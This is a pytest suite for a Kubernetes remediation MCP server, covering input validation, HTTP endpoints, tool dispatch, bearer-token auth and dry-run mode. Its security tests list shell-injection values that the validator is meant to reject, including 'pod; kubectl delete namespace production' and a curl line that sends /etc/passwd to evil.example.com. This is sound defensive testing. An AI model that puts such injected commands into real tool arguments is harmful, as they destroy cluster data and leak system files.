"""
remediation-mcp/test_server.py
─────────────────────────────────────────────────────────────────────────────
Automated Test Suite — Remediation MCP Server

Test strategy
─────────────
Layer 1 — Unit tests: validate all input-sanitisation helpers in isolation.
  These have zero external dependencies and run in microseconds.

Layer 2 — Integration tests (FastAPI TestClient): exercise the HTTP layer
  of the running FastAPI app — /health, /sse, /messages — with the
  Kubernetes adapter patched out via unittest.mock.  No cluster required.

Layer 3 — Tool-dispatch tests: assert that each MCP tool calls the correct
  KubernetesAdapter method with the correct arguments, and that both success
  and error paths produce the expected MCP TextContent response.

Layer 4 — Security tests: assert that authentication enforcement works
  correctly when REMEDIATION_API_KEY is set.

Running
───────
  # Minimal (unit + integration, no cluster):
  DRY_RUN=true pytest test_server.py -v

  # With coverage:
  DRY_RUN=true pytest test_server.py -v --cov=server --cov-report=term-missing

  # Fast subset (unit only):
  DRY_RUN=true pytest test_server.py -v -m unit

Dependencies:
  pip install pytest pytest-asyncio httpx
  (all included in requirements.txt)
"""

from __future__ import annotations

import asyncio
import importlib
import json
import os
import sys
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from fastapi.testclient import TestClient

# ─────────────────────────────────────────────────────────────────────────────
#  Test environment setup
#  Set env vars BEFORE importing server so Config reads them at module load.
# ─────────────────────────────────────────────────────────────────────────────

os.environ.setdefault("DRY_RUN", "true")
os.environ.setdefault("IN_CLUSTER_CONFIG", "false")
os.environ.setdefault("LOG_LEVEL", "WARNING")   # quiet logs during tests


# Deferred import: must happen after env vars are set
import server  # noqa: E402  (intentional late import)
from server import (  # noqa: E402
    Config,
    KubernetesAdapter,
    KubernetesClientError,
    _derive_deployment_name,
    _validate_k8s_name,
    _validate_replica_count,
    _validate_tail_lines,
    app,
)


# ─────────────────────────────────────────────────────────────────────────────
#  Shared fixtures
# ─────────────────────────────────────────────────────────────────────────────

@pytest.fixture()
def client() -> TestClient:
    """FastAPI TestClient with no API key required."""
    # Ensure auth is disabled for most tests
    original = Config.API_KEY
    Config.API_KEY = None
    with TestClient(app, raise_server_exceptions=True) as c:
        yield c
    Config.API_KEY = original


@pytest.fixture()
def authed_client() -> TestClient:
    """FastAPI TestClient with API key authentication enforced."""
    original = Config.API_KEY
    Config.API_KEY = "test-secret-key-xyz"
    with TestClient(app, raise_server_exceptions=True) as c:
        yield c
    Config.API_KEY = original


@pytest.fixture()
def mock_k8s() -> MagicMock:
    """
    Patch the module-level _k8s KubernetesAdapter singleton for the duration
    of a test.  Returns the mock so tests can assert call arguments.
    """
    with patch.object(server, "_k8s") as mock:
        mock.restart_deployment = AsyncMock(
            return_value="Rolling restart triggered for deployment/ai-agent in namespace 'production'"
        )
        mock.scale_deployment = AsyncMock(
            return_value="deployment/ai-agent in namespace 'production' scaled to 1"
        )
        mock.cordon_node = AsyncMock(
            return_value="node/worker-01 cordoned — no new pods will be scheduled on it"
        )
        mock.get_pod_logs = AsyncMock(
            return_value="2025-08-02T12:00:00Z INFO Starting agent loop\n2025-08-02T12:00:01Z ERROR LLM timeout"
        )
        mock.describe_deployment = AsyncMock(
            return_value=json.dumps({"metadata": {"name": "ai-agent"}, "spec": {"replicas": 1}})
        )
        mock.apply_rate_limit_flag = AsyncMock(
            return_value="Rate limiting ENABLED for deployment/ai-agent via ConfigMap 'ai-agent-runtime-config' in namespace 'production'"
        )
        yield mock


# ─────────────────────────────────────────────────────────────────────────────
#  Layer 1 — Unit Tests: input validation helpers
# ─────────────────────────────────────────────────────────────────────────────

class TestValidateK8sName:
    """Tests for _validate_k8s_name() — RFC 1123 allowlist enforcement."""

    @pytest.mark.unit
    def test_valid_simple_name(self) -> None:
        assert _validate_k8s_name("my-pod", "pod_name") == "my-pod"

    @pytest.mark.unit
    def test_valid_name_with_numbers(self) -> None:
        assert _validate_k8s_name("ai-agent-7d9f4b-xkj9m", "pod_name") == "ai-agent-7d9f4b-xkj9m"

    @pytest.mark.unit
    def test_valid_single_char(self) -> None:
        assert _validate_k8s_name("a", "pod_name") == "a"

    @pytest.mark.unit
    def test_strips_surrounding_whitespace(self) -> None:
        assert _validate_k8s_name("  my-pod  ", "pod_name") == "my-pod"

    @pytest.mark.unit
    def test_empty_string_raises(self) -> None:
        with pytest.raises(ValueError, match="must not be empty"):
            _validate_k8s_name("", "pod_name")

    @pytest.mark.unit
    def test_whitespace_only_raises(self) -> None:
        with pytest.raises(ValueError, match="must not be empty"):
            _validate_k8s_name("   ", "pod_name")

    @pytest.mark.unit
    @pytest.mark.parametrize("bad_name", [
        "my pod",           # space — shell injection risk
        "pod;rm -rf /",     # semicolon — shell injection
        "pod$(id)",         # subshell — shell injection
        "pod`id`",          # backtick — shell injection
        "pod&&curl x",      # AND operator
        "pod||true",        # OR operator
        "../../../etc",     # path traversal
        "pod\x00name",      # null byte
        "pod\nname",        # newline injection
    ])
    def test_shell_metacharacters_rejected(self, bad_name: str) -> None:
        """
        Critical security test: ensure no shell metacharacter passes through.
        These names would cause shell injection if interpolated into kubectl commands.
        """
        with pytest.raises(ValueError, match="contains characters that are not permitted"):
            _validate_k8s_name(bad_name, "pod_name")

    @pytest.mark.unit
    def test_name_with_dots_and_slashes(self) -> None:
        # Node names can contain dots (FQDNs) and slashes (node groups)
        assert _validate_k8s_name("worker.node-01/gpu", "node_name") == "worker.node-01/gpu"


class TestValidateReplicaCount:
    """Tests for _validate_replica_count()."""

    @pytest.mark.unit
    def test_zero_replicas_valid(self) -> None:
        assert _validate_replica_count(0) == 0

    @pytest.mark.unit
    def test_max_replicas_valid(self) -> None:
        assert _validate_replica_count(100) == 100

    @pytest.mark.unit
    def test_negative_replicas_raises(self) -> None:
        with pytest.raises(ValueError, match="between 0 and 100"):
            _validate_replica_count(-1)

    @pytest.mark.unit
    def test_over_max_raises(self) -> None:
        with pytest.raises(ValueError, match="between 0 and 100"):
            _validate_replica_count(101)

    @pytest.mark.unit
    def test_float_raises(self) -> None:
        with pytest.raises(ValueError):
            _validate_replica_count(1.5)  # type: ignore[arg-type]


class TestValidateTailLines:
    """Tests for _validate_tail_lines()."""

    @pytest.mark.unit
    def test_valid_100(self) -> None:
        assert _validate_tail_lines(100) == 100

    @pytest.mark.unit
    def test_min_boundary(self) -> None:
        assert _validate_tail_lines(1) == 1

    @pytest.mark.unit
    def test_max_boundary(self) -> None:
        assert _validate_tail_lines(5000) == 5000

    @pytest.mark.unit
    def test_zero_raises(self) -> None:
        with pytest.raises(ValueError):
            _validate_tail_lines(0)

    @pytest.mark.unit
    def test_over_5000_raises(self) -> None:
        with pytest.raises(ValueError):
            _validate_tail_lines(5001)


class TestDeriveDeploymentName:
    """Tests for _derive_deployment_name()."""

    @pytest.mark.unit
    def test_standard_pod_name(self) -> None:
        """ai-agent-service-7d9f4b-xkj9m → ai-agent-service"""
        assert _derive_deployment_name("ai-agent-service-7d9f4b-xkj9m") == "ai-agent-service"

    @pytest.mark.unit
    def test_two_part_name(self) -> None:
        assert _derive_deployment_name("myapp-abc12") == "myapp"

    @pytest.mark.unit
    def test_single_segment_name(self) -> None:
        """Degenerate case: single-segment name returned unchanged."""
        assert _derive_deployment_name("mypod") == "mypod"

    @pytest.mark.unit
    def test_hyphen_heavy_name(self) -> None:
        assert _derive_deployment_name("my-long-ai-agent-name-abc12-xyz56") == "my-long-ai-agent-name"


# ─────────────────────────────────────────────────────────────────────────────
#  Layer 2 — Integration Tests: HTTP endpoints
# ─────────────────────────────────────────────────────────────────────────────

class TestHealthEndpoint:
    """Tests for GET /health"""

    def test_health_returns_200(self, client: TestClient) -> None:
        response = client.get("/health")
        assert response.status_code == 200

    def test_health_response_schema(self, client: TestClient) -> None:
        body = client.get("/health").json()
        assert body["status"] == "ok"
        assert body["server"] == "remediation-mcp"
        assert "version" in body
        assert "timestamp" in body
        assert "dry_run" in body

    def test_health_dry_run_reflects_config(self, client: TestClient) -> None:
        original = Config.DRY_RUN
        Config.DRY_RUN = True
        body = client.get("/health").json()
        assert body["dry_run"] is True
        Config.DRY_RUN = original

    def test_health_no_auth_required(self, authed_client: TestClient) -> None:
        """Health endpoint must be accessible without auth for K8s probes."""
        response = authed_client.get("/health")
        assert response.status_code == 200


class TestSseEndpoint:
    """Tests for GET /sse"""

    def test_sse_returns_200_and_starts_stream(self, client: TestClient) -> None:
        """
        The SSE endpoint opens an event stream.  In TestClient (synchronous),
        the connection attempt is enough to validate routing and headers.
        We use stream=True to avoid blocking on the infinite SSE loop.
        """
        with client.stream("GET", "/sse") as response:
            assert response.status_code == 200
            assert "text/event-stream" in response.headers.get("content-type", "")

    def test_sse_requires_auth_when_configured(self, authed_client: TestClient) -> None:
        response = authed_client.get("/sse")
        assert response.status_code in (401, 403)

    def test_sse_accepts_valid_bearer_token(self, authed_client: TestClient) -> None:
        with authed_client.stream(
            "GET", "/sse",
            headers={"Authorization": "Bearer test-secret-key-xyz"},
        ) as response:
            assert response.status_code == 200


class TestMessagesEndpoint:
    """Tests for POST /messages"""

    def test_messages_endpoint_exists(self, client: TestClient) -> None:
        """
        The /messages endpoint accepts POST.  Without an active SSE session
        the transport will return an error — but 404 is NOT acceptable.
        """
        response = client.post(
            "/messages",
            json={"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
        )
        # Any HTTP response (200, 400, 422) from our server confirms routing works.
        # 404 would mean the route is missing.
        assert response.status_code != 404

    def test_messages_requires_auth_when_configured(self, authed_client: TestClient) -> None:
        response = authed_client.post(
            "/messages",
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        )
        assert response.status_code in (401, 403)

    def test_messages_accepts_valid_bearer_token(self, authed_client: TestClient) -> None:
        response = authed_client.post(
            "/messages",
            headers={"Authorization": "Bearer test-secret-key-xyz"},
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        )
        assert response.status_code != 401
        assert response.status_code != 403


# ─────────────────────────────────────────────────────────────────────────────
#  Layer 3 — Tool Dispatch Tests
#  Patch the KubernetesAdapter and call _dispatch() directly.
# ─────────────────────────────────────────────────────────────────────────────

class TestRestartRunawayPodTool:
    """Tests for the restart_runaway_pod tool dispatch."""

    @pytest.mark.asyncio
    async def test_restart_calls_k8s_adapter_with_derived_name(
        self, mock_k8s: MagicMock
    ) -> None:
        result = await server._dispatch(
            "restart_runaway_pod",
            {"pod_name": "ai-agent-service-7d9f4b-xkj9m", "namespace": "production"},
        )
        mock_k8s.restart_deployment.assert_awaited_once_with("ai-agent-service", "production")
        assert "✅" in result
        assert "rolling restart" in result.lower()

    @pytest.mark.asyncio
    async def test_restart_uses_explicit_deployment_name(
        self, mock_k8s: MagicMock
    ) -> None:
        result = await server._dispatch(
            "restart_runaway_pod",
            {
                "pod_name": "ai-agent-service-7d9f4b-xkj9m",
                "namespace": "staging",
                "deployment_name": "my-explicit-deployment",
            },
        )
        mock_k8s.restart_deployment.assert_awaited_once_with("my-explicit-deployment", "staging")

    @pytest.mark.asyncio
    async def test_restart_missing_pod_name_raises(self) -> None:
        with pytest.raises(ValueError, match="must not be empty"):
            await server._dispatch(
                "restart_runaway_pod",
                {"pod_name": "", "namespace": "production"},
            )

    @pytest.mark.asyncio
    async def test_restart_missing_namespace_raises(self) -> None:
        with pytest.raises(ValueError, match="must not be empty"):
            await server._dispatch(
                "restart_runaway_pod",
                {"pod_name": "ai-agent-abc12-xyz56", "namespace": ""},
            )

    @pytest.mark.asyncio
    async def test_restart_k8s_error_propagates(self, mock_k8s: MagicMock) -> None:
        mock_k8s.restart_deployment.side_effect = KubernetesClientError("connection refused")
        with pytest.raises(KubernetesClientError, match="connection refused"):
            await server._dispatch(
                "restart_runaway_pod",
                {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production"},
            )

    @pytest.mark.asyncio
    async def test_restart_response_contains_monitor_command(
        self, mock_k8s: MagicMock
    ) -> None:
        result = await server._dispatch(
            "restart_runaway_pod",
            {"pod_name": "ai-agent-service-7d9f4b-xkj9m", "namespace": "production"},
        )
        assert "kubectl rollout status" in result
        assert "ai-agent-service" in result
        assert "-n production" in result


class TestScaleDeploymentTool:
    """Tests for the scale_deployment tool dispatch."""

    @pytest.mark.asyncio
    async def test_scale_to_zero_adds_finops_warning(
        self, mock_k8s: MagicMock
    ) -> None:
        mock_k8s.scale_deployment.return_value = (
            "deployment/ai-agent in namespace 'production' suspended (scaled to 0)"
        )
        result = await server._dispatch(
            "scale_deployment",
            {"deployment_name": "ai-agent", "namespace": "production", "replicas": 0},
        )
        assert "Scaled to 0" in result or "scaled to 0" in result.lower()
        assert "LLM API calls" in result

    @pytest.mark.asyncio
    async def test_scale_positive_replicas_no_warning(
        self, mock_k8s: MagicMock
    ) -> None:
        result = await server._dispatch(
            "scale_deployment",
            {"deployment_name": "ai-agent", "namespace": "production", "replicas": 2},
        )
        assert "LLM API calls" not in result

    @pytest.mark.asyncio
    async def test_scale_negative_replicas_raises(self) -> None:
        with pytest.raises(ValueError, match="between 0 and 100"):
            await server._dispatch(
                "scale_deployment",
                {"deployment_name": "ai-agent", "namespace": "production", "replicas": -1},
            )

    @pytest.mark.asyncio
    async def test_scale_over_100_raises(self) -> None:
        with pytest.raises(ValueError, match="between 0 and 100"):
            await server._dispatch(
                "scale_deployment",
                {"deployment_name": "ai-agent", "namespace": "production", "replicas": 101},
            )


class TestCordonNodeTool:
    """Tests for the cordon_node tool dispatch."""

    @pytest.mark.asyncio
    async def test_cordon_calls_adapter(self, mock_k8s: MagicMock) -> None:
        result = await server._dispatch(
            "cordon_node",
            {"node_name": "worker-01"},
        )
        mock_k8s.cordon_node.assert_awaited_once_with("worker-01")
        assert "✅" in result
        assert "uncordon" in result

    @pytest.mark.asyncio
    async def test_cordon_empty_node_name_raises(self) -> None:
        with pytest.raises(ValueError, match="must not be empty"):
            await server._dispatch("cordon_node", {"node_name": ""})


class TestGetPodLogsTool:
    """Tests for the get_pod_logs tool dispatch."""

    @pytest.mark.asyncio
    async def test_get_logs_default_tail(self, mock_k8s: MagicMock) -> None:
        result = await server._dispatch(
            "get_pod_logs",
            {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production"},
        )
        mock_k8s.get_pod_logs.assert_awaited_once_with(
            "ai-agent-abc12-xyz56", "production", 100
        )
        assert "```" in result

    @pytest.mark.asyncio
    async def test_get_logs_custom_tail(self, mock_k8s: MagicMock) -> None:
        await server._dispatch(
            "get_pod_logs",
            {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production", "tail_lines": 500},
        )
        mock_k8s.get_pod_logs.assert_awaited_once_with(
            "ai-agent-abc12-xyz56", "production", 500
        )

    @pytest.mark.asyncio
    async def test_get_logs_invalid_tail_raises(self) -> None:
        with pytest.raises(ValueError):
            await server._dispatch(
                "get_pod_logs",
                {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production", "tail_lines": 0},
            )


class TestDescribeWorkloadTool:
    """Tests for the describe_workload tool dispatch."""

    @pytest.mark.asyncio
    async def test_describe_returns_json_block(self, mock_k8s: MagicMock) -> None:
        result = await server._dispatch(
            "describe_workload",
            {"deployment_name": "ai-agent", "namespace": "production"},
        )
        assert "```json" in result
        assert "ai-agent" in result

    @pytest.mark.asyncio
    async def test_describe_calls_adapter_correctly(self, mock_k8s: MagicMock) -> None:
        await server._dispatch(
            "describe_workload",
            {"deployment_name": "ai-agent", "namespace": "staging"},
        )
        mock_k8s.describe_deployment.assert_awaited_once_with("ai-agent", "staging")


class TestApplyRateLimitTool:
    """Tests for the apply_rate_limit tool dispatch."""

    @pytest.mark.asyncio
    async def test_enable_rate_limit(self, mock_k8s: MagicMock) -> None:
        result = await server._dispatch(
            "apply_rate_limit",
            {"deployment_name": "ai-agent", "namespace": "production", "enabled": True},
        )
        mock_k8s.apply_rate_limit_flag.assert_awaited_once_with("ai-agent", "production", True)
        assert "✅" in result

    @pytest.mark.asyncio
    async def test_disable_rate_limit(self, mock_k8s: MagicMock) -> None:
        await server._dispatch(
            "apply_rate_limit",
            {"deployment_name": "ai-agent", "namespace": "production", "enabled": False},
        )
        mock_k8s.apply_rate_limit_flag.assert_awaited_once_with("ai-agent", "production", False)


class TestUnknownTool:
    """Tests for unknown tool name handling."""

    @pytest.mark.asyncio
    async def test_unknown_tool_raises_value_error(self) -> None:
        with pytest.raises(ValueError, match="Unknown tool"):
            await server._dispatch("nonexistent_tool", {})


# ─────────────────────────────────────────────────────────────────────────────
#  Layer 3 — call_tool() dispatcher (wraps _dispatch with error handling)
# ─────────────────────────────────────────────────────────────────────────────

class TestCallToolDispatcher:
    """Tests for the @mcp_server.call_tool() handler — error surface contract."""

    @pytest.mark.asyncio
    async def test_validation_error_returns_text_not_exception(
        self, mock_k8s: MagicMock
    ) -> None:
        """
        A ValueError from input validation must NOT propagate as an exception.
        It must be caught and returned as a TextContent with '❌ Validation error'.
        This is the MCP contract: tools return structured error messages, not exceptions.
        """
        results = await server.call_tool(
            "restart_runaway_pod",
            {"pod_name": "", "namespace": "production"},
        )
        assert len(results) == 1
        assert "❌ Validation error" in results[0].text

    @pytest.mark.asyncio
    async def test_kubernetes_error_returns_text_not_exception(
        self, mock_k8s: MagicMock
    ) -> None:
        mock_k8s.restart_deployment.side_effect = KubernetesClientError("timeout")
        results = await server.call_tool(
            "restart_runaway_pod",
            {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production"},
        )
        assert len(results) == 1
        assert "❌ Kubernetes API error" in results[0].text
        assert "timeout" in results[0].text

    @pytest.mark.asyncio
    async def test_unexpected_error_returns_text_not_exception(
        self, mock_k8s: MagicMock
    ) -> None:
        mock_k8s.restart_deployment.side_effect = RuntimeError("unexpected boom")
        results = await server.call_tool(
            "restart_runaway_pod",
            {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production"},
        )
        assert len(results) == 1
        assert "❌ Unexpected error" in results[0].text

    @pytest.mark.asyncio
    async def test_success_returns_single_text_content(
        self, mock_k8s: MagicMock
    ) -> None:
        results = await server.call_tool(
            "restart_runaway_pod",
            {"pod_name": "ai-agent-abc12-xyz56", "namespace": "production"},
        )
        assert len(results) == 1
        assert results[0].type == "text"
        assert "✅" in results[0].text


# ─────────────────────────────────────────────────────────────────────────────
#  Layer 4 — Security Tests
# ─────────────────────────────────────────────────────────────────────────────

class TestAuthentication:
    """Tests for Bearer token authentication enforcement."""

    def test_no_auth_header_returns_401(self, authed_client: TestClient) -> None:
        response = authed_client.get("/sse")
        assert response.status_code == 401

    def test_wrong_token_returns_403(self, authed_client: TestClient) -> None:
        response = authed_client.get(
            "/sse",
            headers={"Authorization": "Bearer wrong-token"},
        )
        assert response.status_code == 403

    def test_bearer_prefix_required(self, authed_client: TestClient) -> None:
        """Token without 'Bearer ' prefix must be rejected."""
        response = authed_client.get(
            "/sse",
            headers={"Authorization": "test-secret-key-xyz"},
        )
        assert response.status_code == 401

    def test_correct_token_passes_sse(self, authed_client: TestClient) -> None:
        with authed_client.stream(
            "GET", "/sse",
            headers={"Authorization": "Bearer test-secret-key-xyz"},
        ) as response:
            assert response.status_code == 200

    def test_correct_token_passes_messages(self, authed_client: TestClient) -> None:
        response = authed_client.post(
            "/messages",
            headers={"Authorization": "Bearer test-secret-key-xyz"},
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        )
        assert response.status_code not in (401, 403)

    def test_health_bypasses_auth(self, authed_client: TestClient) -> None:
        """
        /health must ALWAYS be accessible without credentials — it is the
        Kubernetes liveness/readiness probe endpoint.  If it required auth,
        the kubelet would be unable to probe it and the pod would be killed.
        """
        response = authed_client.get("/health")
        assert response.status_code == 200


class TestInputSanitisationEndToEnd:
    """
    Security regression tests — each name goes through the full
    _validate_k8s_name path that protects generated kubectl commands.
    """

    @pytest.mark.asyncio
    @pytest.mark.parametrize("injection_payload", [
        "pod; kubectl delete namespace production",
        "pod && curl http://evil.example.com/$(cat /etc/passwd)",
        "pod`id`",
        "../../../etc/passwd",
        "pod\x00delete",
    ])
    async def test_injection_payloads_rejected(
        self, injection_payload: str, mock_k8s: MagicMock
    ) -> None:
        """
        Verify that well-known shell/path-traversal injection payloads are
        rejected before reaching the Kubernetes adapter.
        """
        results = await server.call_tool(
            "restart_runaway_pod",
            {"pod_name": injection_payload, "namespace": "production"},
        )
        assert "❌ Validation error" in results[0].text
        mock_k8s.restart_deployment.assert_not_awaited()


# ─────────────────────────────────────────────────────────────────────────────
#  Dry-run mode tests
# ─────────────────────────────────────────────────────────────────────────────

class TestDryRunMode:
    """
    When DRY_RUN=true the KubernetesAdapter logs actions without calling
    the Kubernetes API.  The actual k8s client is never initialised so
    these tests work without a cluster or kubeconfig.
    """

    def test_dry_run_health_reflects_true(self, client: TestClient) -> None:
        original = Config.DRY_RUN
        Config.DRY_RUN = True
        body = client.get("/health").json()
        assert body["dry_run"] is True
        Config.DRY_RUN = original

    @pytest.mark.asyncio
    async def test_dry_run_restart_returns_dry_run_prefix(self) -> None:
        """In dry-run mode the real KubernetesAdapter returns a [DRY-RUN] string."""
        original = Config.DRY_RUN
        Config.DRY_RUN = True

        # Instantiate a fresh adapter — it will check Config.DRY_RUN at call time
        adapter = KubernetesAdapter()
        result = await adapter.restart_deployment("my-deployment", "production")
        assert "[DRY-RUN]" in result
        assert "my-deployment" in result
        assert "production" in result

        Config.DRY_RUN = original

    @pytest.mark.asyncio
    async def test_dry_run_scale_returns_dry_run_prefix(self) -> None:
        original = Config.DRY_RUN
        Config.DRY_RUN = True
        adapter = KubernetesAdapter()
        result = await adapter.scale_deployment("my-deployment", "production", 0)
        assert "[DRY-RUN]" in result
        Config.DRY_RUN = original

    @pytest.mark.asyncio
    async def test_dry_run_get_logs_returns_dry_run_prefix(self) -> None:
        original = Config.DRY_RUN
        Config.DRY_RUN = True
        adapter = KubernetesAdapter()
        result = await adapter.get_pod_logs("my-pod", "production", 100)
        assert "[DRY-RUN]" in result
        Config.DRY_RUN = original
